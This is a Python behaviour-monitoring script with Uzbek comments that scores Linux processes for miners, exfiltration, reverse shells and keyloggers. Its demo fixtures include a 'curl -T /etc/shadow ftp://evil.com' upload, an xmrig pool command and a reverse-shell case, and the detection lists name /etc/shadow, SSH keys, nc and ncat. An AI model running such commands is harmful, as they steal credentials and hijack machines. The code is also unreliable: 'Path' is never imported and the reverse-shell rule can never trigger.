#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════════╗
║     NeonOS - System Behavior Intelligence Engine v1.0    ║
║     AI-style OS behavior monitoring & threat analysis    ║
╚══════════════════════════════════════════════════════════╝

OS ichidagi hamma narsani kuzatadi:
  - Processlar nima qilyapti
  - Qaysi faylga kiryapti
  - Qaysi network'ga ulanmoqda
  - "Bu process normalmi yoki shubhalimi?" — o'zi qaror qiladi

Anomaly scoring + behavior profiling + threat classification
"""

import os
import sys
import time
import math
import json
import datetime
import threading
import subprocess
from collections import defaultdict, deque
from dataclasses import dataclass, field
from typing import Optional

CYAN    = "\033[96m"
MAGENTA = "\033[95m"
GREEN   = "\033[92m"
YELLOW  = "\033[93m"
RED     = "\033[91m"
RESET   = "\033[0m"
BOLD    = "\033[1m"
DIM     = "\033[2m"

# ── Normal process behavior baseline ─────────────────────────────────────────
PROCESS_BASELINES = {
    "firefox":   {"max_net_conns": 50, "max_file_opens": 200, "expected_dirs": ["/home", "/tmp", "/proc"]},
    "chrome":    {"max_net_conns": 100,"max_file_opens": 500, "expected_dirs": ["/home", "/tmp"]},
    "python3":   {"max_net_conns": 20, "max_file_opens": 100, "expected_dirs": ["/home", "/usr", "/tmp"]},
    "sshd":      {"max_net_conns": 50, "max_file_opens": 50,  "expected_dirs": ["/etc/ssh", "/home"]},
    "nginx":     {"max_net_conns": 200,"max_file_opens": 100, "expected_dirs": ["/etc/nginx", "/var/www"]},
    "bash":      {"max_net_conns": 5,  "max_file_opens": 50,  "expected_dirs": ["/home", "/tmp", "/etc"]},
    "_default":  {"max_net_conns": 20, "max_file_opens": 100, "expected_dirs": []},
}

# ── Threat categories ─────────────────────────────────────────────────────────
THREAT_SIGNATURES = {
    # Privilege escalation
    "PRIV_ESC_SUDO": {
        "condition": lambda p: p.syscalls.get("setuid", 0) > 5,
        "severity":  "HIGH",
        "desc":      "Ko'p setuid() chaqiruvi — privilege escalation belgisi",
    },
    # Crypto mining
    "CRYPTO_MINER": {
        "condition": lambda p: p.cpu_percent > 90 and p.net_bytes_out > 50000,
        "severity":  "HIGH",
        "desc":      "Yuqori CPU + network — cryptominer bo'lishi mumkin",
    },
    # Data exfiltration
    "DATA_EXFIL": {
        "condition": lambda p: p.net_bytes_out > 100 * 1024 * 1024,
        "severity":  "CRITICAL",
        "desc":      "100MB+ tashqi tarmoqqa yuborildi — ma'lumot o'g'irlanishi",
    },
    # Ransomware
    "RANSOMWARE": {
        "condition": lambda p: p.file_writes > 500 and p.unique_extensions > 10,
        "severity":  "CRITICAL",
        "desc":      "Ko'p fayl yozish + turli kengaytmalar — ransomware belgisi",
    },
    # Reverse shell
    "REVERSE_SHELL": {
        "condition": lambda p: (p.name in ("bash","sh","zsh","cmd") and
                                p.net_conns_out > 1 and p.is_interactive is False),
        "severity":  "CRITICAL",
        "desc":      "Shell + tashqi network ulanishi = reverse shell ehtimoli",
    },
    # Process injection
    "PROC_INJECTION": {
        "condition": lambda p: p.syscalls.get("ptrace", 0) > 0,
        "severity":  "HIGH",
        "desc":      "ptrace() chaqiruvi — process injection belgisi",
    },
    # Keylogger
    "KEYLOGGER": {
        "condition": lambda p: (p.syscalls.get("read", 0) > 1000 and
                                "/dev/input" in " ".join(p.open_files)),
        "severity":  "CRITICAL",
        "desc":      "/dev/input + ko'p read() — keylogger belgisi",
    },
}

# ── Behavior score weights ────────────────────────────────────────────────────
SCORE_WEIGHTS = {
    "cpu_anomaly":        15,
    "memory_anomaly":     10,
    "net_anomaly":        20,
    "file_anomaly":       15,
    "syscall_anomaly":    25,
    "lineage_suspicious": 20,
    "threat_match":       50,
}


@dataclass
class ProcessProfile:
    """Jarayon behavior profili"""
    pid:             int
    name:            str
    cmdline:         str
    parent_pid:      int
    parent_name:     str
    user:            str
    start_time:      float = field(default_factory=time.time)

    # Resource usage
    cpu_percent:     float = 0.0
    mem_percent:     float = 0.0
    mem_rss:         int   = 0

    # Network behavior
    net_conns_out:   int   = 0
    net_conns_in:    int   = 0
    net_bytes_out:   int   = 0
    net_bytes_in:    int   = 0
    remote_ips:      list  = field(default_factory=list)

    # File behavior
    open_files:      list  = field(default_factory=list)
    file_reads:      int   = 0
    file_writes:     int   = 0
    unique_extensions: int = 0
    sensitive_access: list = field(default_factory=list)

    # Syscall behavior
    syscalls:        dict  = field(default_factory=dict)

    # Flags
    is_interactive:  bool  = True
    is_privileged:   bool  = False
    has_network:     bool  = False

    # Scoring
    behavior_score:  int   = 0     # 0=normal, 100=malicious
    threat_flags:    list  = field(default_factory=list)
    anomalies:       list  = field(default_factory=list)


class BehaviorEngine:
    """Xatti-harakat tahlil mexanizmi"""

    def __init__(self):
        self.profiles:    dict[int, ProcessProfile] = {}
        self.history:     deque = deque(maxlen=10000)
        self.alerts:      list  = []
        self._lock        = threading.Lock()

    def ingest_process(self, proc_data: dict) -> ProcessProfile:
        """Jarayon ma'lumotlarini qabul qiladi va profil yaratadi"""
        pid  = proc_data.get("pid", 0)
        name = proc_data.get("name", "unknown")

        profile = ProcessProfile(
            pid        = pid,
            name       = name,
            cmdline    = proc_data.get("cmdline", ""),
            parent_pid = proc_data.get("ppid", 0),
            parent_name = proc_data.get("parent_name", ""),
            user       = proc_data.get("user", "root"),
        )

        # Resource
        profile.cpu_percent   = proc_data.get("cpu", 0.0)
        profile.mem_percent   = proc_data.get("mem", 0.0)
        profile.mem_rss       = proc_data.get("rss", 0)

        # Network
        profile.net_conns_out = proc_data.get("net_out", 0)
        profile.net_bytes_out = proc_data.get("bytes_out", 0)
        profile.remote_ips    = proc_data.get("remote_ips", [])

        # Files
        profile.open_files     = proc_data.get("open_files", [])
        profile.file_writes    = proc_data.get("file_writes", 0)
        profile.file_reads     = proc_data.get("file_reads", 0)

        # Flags
        profile.is_privileged  = proc_data.get("uid", 1000) == 0
        profile.syscalls       = proc_data.get("syscalls", {})

        # Analyze
        self._score_behavior(profile)

        with self._lock:
            self.profiles[pid] = profile
        return profile

    def _score_behavior(self, p: ProcessProfile):
        """Behavior scoring — normal yoki shubhali?"""
        score  = 0
        baseline = PROCESS_BASELINES.get(p.name, PROCESS_BASELINES["_default"])

        # CPU anomaly
        if p.cpu_percent > 90:
            score += SCORE_WEIGHTS["cpu_anomaly"]
            p.anomalies.append(f"Yuqori CPU: {p.cpu_percent:.1f}%")

        # Network anomaly
        if p.net_conns_out > baseline["max_net_conns"]:
            score += SCORE_WEIGHTS["net_anomaly"]
            p.anomalies.append(f"Ko'p network ulanish: {p.net_conns_out} (baseline: {baseline['max_net_conns']})")

        # File anomaly
        if p.file_writes > baseline["max_file_opens"]:
            score += SCORE_WEIGHTS["file_anomaly"]
            p.anomalies.append(f"Ko'p fayl yozish: {p.file_writes}")

        # Sensitive file access
        sensitive_paths = ["/etc/passwd", "/etc/shadow", "/etc/sudoers",
                           "/.ssh/", "/root/", "/proc/kcore"]
        for f in p.open_files:
            for sp in sensitive_paths:
                if sp in f:
                    p.sensitive_access.append(f)
                    score += 10
                    p.anomalies.append(f"Maxfiy fayl kirish: {f}")
                    break

        # Lineage check: kim ishga tushirgan?
        suspicious_parents = ["python3", "bash", "perl", "php", "ruby", "nc", "ncat"]
        if (p.parent_name in suspicious_parents and
                p.name in ("bash", "sh", "zsh") and
                not p.is_interactive):
            score += SCORE_WEIGHTS["lineage_suspicious"]
            p.anomalies.append(f"Shubhali parent: {p.parent_name} → {p.name}")

        # Threat signature matching
        for threat_name, threat in THREAT_SIGNATURES.items():
            try:
                if threat["condition"](p):
                    score += SCORE_WEIGHTS["threat_match"]
                    p.threat_flags.append({
                        "name":     threat_name,
                        "severity": threat["severity"],
                        "desc":     threat["desc"],
                    })
            except (AttributeError, TypeError):
                pass

        p.behavior_score = min(score, 100)

        # Alert on high score
        if p.behavior_score >= 60:
            self._raise_alert(p)

    def _raise_alert(self, p: ProcessProfile):
        color   = RED if p.behavior_score >= 80 else MAGENTA if p.behavior_score >= 60 else YELLOW
        ts      = datetime.datetime.now().strftime("%H:%M:%S")
        level   = "CRITICAL" if p.behavior_score >= 80 else "HIGH" if p.behavior_score >= 60 else "MEDIUM"

        alert = {
            "ts":    ts,
            "pid":   p.pid,
            "name":  p.name,
            "score": p.behavior_score,
            "level": level,
            "flags": p.threat_flags,
        }
        self.alerts.append(alert)

        print(f"\n{color}{BOLD}[{ts}] 🧠 BEHAVIOR ALERT [{level}]{RESET}")
        print(f"  {DIM}Process: {p.name} (PID: {p.pid}) | User: {p.user}{RESET}")
        print(f"  {DIM}CMD: {p.cmdline[:60]}{RESET}")
        print(f"  {color}Behavior Score: {p.behavior_score}/100{RESET}")

        for a in p.anomalies[:5]:
            print(f"  {YELLOW}  • {a}{RESET}")

        for t in p.threat_flags:
            tcolor = RED if t["severity"] == "CRITICAL" else MAGENTA
            print(f"  {tcolor}  ⚠ [{t['severity']}] {t['name']}: {t['desc']}{RESET}")

    def scan_running_processes(self) -> list:
        """Tizimda ishlayotgan jarayonlarni skan qiladi"""
        processes = []
        proc_path = Path("/proc")
        if not proc_path.exists():
            return processes

        for pid_dir in proc_path.iterdir():
            if not pid_dir.name.isdigit():
                continue
            try:
                pid  = int(pid_dir.name)
                name_file = pid_dir / "comm"
                cmd_file  = pid_dir / "cmdline"
                stat_file = pid_dir / "status"

                name = name_file.read_text().strip() if name_file.exists() else "?"
                cmd  = cmd_file.read_text().replace("\x00", " ").strip()[:100] if cmd_file.exists() else ""

                uid = 0
                ppid = 0
                if stat_file.exists():
                    for line in stat_file.read_text().split("\n"):
                        if line.startswith("Uid:"):
                            uid = int(line.split()[1])
                        elif line.startswith("PPid:"):
                            ppid = int(line.split()[1])

                # CPU/Mem (simplified)
                proc_data = {
                    "pid":    pid,
                    "name":   name,
                    "cmdline": cmd,
                    "ppid":   ppid,
                    "uid":    uid,
                }
                processes.append(proc_data)
            except (OSError, PermissionError, ValueError):
                continue

        return processes

    def run_full_scan(self):
        """To'liq tizim skanini o'tkazadi"""
        print(f"\n{CYAN}[*] Jarayonlar skanlanmoqda...{RESET}")
        procs = self.scan_running_processes()
        print(f"  {DIM}{len(procs)} ta jarayon topildi{RESET}")

        suspicious = []
        for proc_data in procs:
            profile = self.ingest_process(proc_data)
            if profile.behavior_score > 0:
                suspicious.append(profile)

        return suspicious

    def display_dashboard(self):
        """Real-time security dashboard"""
        print(f"\n{CYAN}{BOLD}{'═'*65}{RESET}")
        print(f"{CYAN}{BOLD}  🧠 SYSTEM BEHAVIOR INTELLIGENCE ENGINE — DASHBOARD{RESET}")
        print(f"{CYAN}{'═'*65}{RESET}")
        print(f"  {DIM}Vaqt: {datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}{RESET}")
        print(f"  {DIM}Kuzatilayotgan jarayonlar: {len(self.profiles)}{RESET}")
        print(f"  {DIM}Jami alertlar: {len(self.alerts)}{RESET}")
        print()

        if not self.profiles:
            print(f"  {GREEN}✓ Hech qanday shubhali jarayon topilmadi{RESET}")
        else:
            # Sort by score
            sorted_procs = sorted(self.profiles.values(),
                                  key=lambda x: -x.behavior_score)
            print(f"  {'PID':<8} {'NAME':<20} {'SCORE':<8} {'USER':<10} STATUS")
            print(f"  {'─'*60}")
            for p in sorted_procs[:20]:
                color = RED if p.behavior_score >= 80 else \
                        MAGENTA if p.behavior_score >= 60 else \
                        YELLOW if p.behavior_score >= 30 else \
                        GREEN
                status = "CRITICAL" if p.behavior_score >= 80 else \
                         "HIGH" if p.behavior_score >= 60 else \
                         "LOW" if p.behavior_score > 0 else "CLEAN"
                print(f"  {DIM}{p.pid:<8}{RESET} {color}{p.name:<20}{RESET} "
                      f"{color}{p.behavior_score:<8}{RESET} {DIM}{p.user:<10}{RESET} "
                      f"{color}{status}{RESET}")

        print(f"\n{CYAN}{'═'*65}{RESET}")


def demo_simulation():
    """Demo: simulyatsiya qilingan jarayonlar tahlili"""
    print(f"""
{CYAN}{BOLD}
╔══════════════════════════════════════════════════════════════╗
║   NeonOS System Behavior Intelligence Engine                ║
║   AI-style process & threat analysis                        ║
╚══════════════════════════════════════════════════════════════╝
{RESET}""")

    engine = BehaviorEngine()

    # Normal jarayonlar
    normal_procs = [
        {"pid": 1234, "name": "firefox", "cmdline": "firefox https://google.com",
         "ppid": 1, "uid": 1000, "user": "user", "cpu": 15.0, "net_out": 30,
         "open_files": ["/home/user/.cache"], "file_writes": 5},
        {"pid": 5678, "name": "nginx", "cmdline": "nginx -g daemon off",
         "ppid": 1, "uid": 0, "user": "www-data", "cpu": 2.0, "net_out": 50,
         "open_files": ["/var/www/html/index.html"], "file_writes": 0},
    ]

    # Shubhali jarayonlar
    suspicious_procs = [
        # Cryptominer
        {"pid": 9001, "name": "xmrig", "cmdline": "xmrig -o pool.minexmr.com:4444",
         "ppid": 1, "uid": 1000, "user": "user", "cpu": 97.5, "net_out": 5,
         "bytes_out": 200000, "open_files": [], "file_writes": 0,
         "syscalls": {"read": 500}},
        # Reverse shell
        {"pid": 9002, "name": "bash", "cmdline": "bash -i",
         "ppid": 9003, "parent_name": "python3", "uid": 1000, "user": "user",
         "cpu": 0.1, "net_out": 2, "bytes_out": 500,
         "remote_ips": ["185.220.101.5"], "open_files": [], "file_writes": 0,
         "syscalls": {}},
        # Data exfiltration
        {"pid": 9003, "name": "curl", "cmdline": "curl -T /etc/shadow ftp://evil.com",
         "ppid": 9002, "uid": 0, "user": "root", "cpu": 5.0, "net_out": 1,
         "bytes_out": 500 * 1024 * 1024,   # 500 MB!
         "open_files": ["/etc/shadow", "/etc/passwd"], "file_writes": 0,
         "syscalls": {"read": 1000}},
        # Keylogger
        {"pid": 9004, "name": "logger_svc", "cmdline": "./logger_svc",
         "ppid": 1, "uid": 0, "user": "root", "cpu": 0.5, "net_out": 1,
         "bytes_out": 1000,
         "open_files": ["/dev/input/event0", "/dev/input/event1"],
         "file_writes": 50, "syscalls": {"read": 5000}},
    ]

    print(f"{CYAN}[*] Normal jarayonlar tahlili...{RESET}")
    for p in normal_procs:
        engine.ingest_process(p)

    time.sleep(0.5)

    print(f"\n{YELLOW}[*] Shubhali jarayonlar tahlili...{RESET}")
    for p in suspicious_procs:
        engine.ingest_process(p)

    time.sleep(0.5)

    engine.display_dashboard()

    # Real scan
    print(f"\n{CYAN}[*] Haqiqiy tizim jarayonlarini skan qilish...{RESET}")
    real_procs = engine.scan_running_processes()
    print(f"  {GREEN}{len(real_procs)} ta jarayon topildi{RESET}")


if __name__ == "__main__":
    demo_simulation()
